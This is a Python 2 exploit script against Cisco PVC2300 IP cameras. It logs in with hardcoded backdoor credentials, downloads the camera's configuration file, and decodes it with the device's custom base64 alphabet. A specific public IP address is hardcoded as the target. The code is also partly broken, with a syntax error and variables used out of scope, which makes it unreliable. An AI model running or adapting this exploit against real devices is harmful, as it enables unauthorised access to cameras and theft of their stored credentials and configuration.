#!/usr/bin/env python
import string
import base64
import urllib2

from urllib import urlencode
from urllib2 import urlopen, Request
from base64 import b64decode

target = ""


def build_url(options):
    return "http://{0}/oamp/System.xml?{1}".format(target, options)


def get_sessionID():
    url = build_url("action=login&user=L1_admin&password=L1_51")
    return urllib2.urlopen(url).info().getheader('sessionID')


def decode(data, key):
    stdkey = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"
    translated = data.translate(string.maketrans(key, stdkey))
    return base64.b64decode(translated)

def get_config(session):
    url = build_url("action=downloadConfigurationFile")
    req = urllib2.Request(url)
    req.add_header('sessionID', sessionID)
    data = urllib2.urlopen(req).read()
    return decode(data, "ACEGIKMOQSUWYBDFHJLNPRTVXZacegikmoqsuwybdfhjlnprtvxz0246813579=+")



def URLEncode(**kwargs):
    result = ''

    print(urlencode(kwargs))
    for k in kwargs.iteritems():
        result += "{0}={1}%k"
    return result


# perform a HTTP request and return a specific header
def getHeader(urlPath, header):
    url = build_url(urlPath)
    return urllib2.urlopen(url).info().getheader(header)

# Base CameraExploit class
class CameraExploit(object):
    b64_stdkey = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"
    config = ""

    def b64_decode(self, data):
        translated = data.translate(string.maketrans(self.b64_key, self.b64_stdkey)
        return b64decode(translated)

    def run(self):
        pass

    def getConfig(self):
        pass


class CiscoPVC2300(CameraExploit):

    target = "58.166.142.3"
    b64_key = "ACEGIKMOQSUWYBDFHJLNPRTVXZacegikmoqsuwybdfhjlnprtvxz0246813579=+"

    def run(self):
        # get session ID
        params = urlencode(action=login, user=L1_admin, password=L1_51)
        url = "http://{0}/oamp/System.xml?{1}".format(target, params)
        sessionID = urlopen(url).info().getheader('sessionID')

        # get encoded config
        params = urlencode(action=downloadConfigurationFile)
        url = "http://{0}/oamp/System.xml?{1}".format(target, params)
        req = Request(url)
        req.add_header('sessionID', sessionID)
        encoded = urlopen(req).read()

        # decode config
        translated = data.translate(string.maketrans(key, stdkey))
        self.config = base64.b64decode(translated)

    def getConfig(self):
        return self.config



x = CiscoPVC2300()
x.getConfig()



#sessionID = get_sessionID()
#print "using session id {0}".format(sessionID)
#config = get_config(sessionID)
#print config
